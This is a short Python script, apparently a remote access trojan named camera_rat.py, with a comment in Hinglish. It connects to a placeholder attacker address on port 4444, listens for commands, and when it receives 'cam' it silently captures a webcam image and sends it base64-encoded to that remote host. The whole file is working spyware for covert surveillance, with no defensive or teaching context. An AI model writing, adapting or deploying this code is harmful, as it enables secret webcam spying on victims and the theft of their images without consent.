# camera_rat.py
import socket, subprocess, cv2, base64
import numpy as np
from io import BytesIO

s = socket.socket()
s.connect(('YOUR_IP', 4444))  # Apna PC IP

def capture_camera():
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    cap.release()
    _, buffer = cv2.imencode('.jpg', frame)
    jpg_as_text = base64.b64encode(buffer)
    return jpg_as_text

while True:
    cmd = s.recv(1024).decode()
    if cmd == 'cam':
        img = capture_camera()
        s.send(img)
    elif cmd == 'quit':
        break
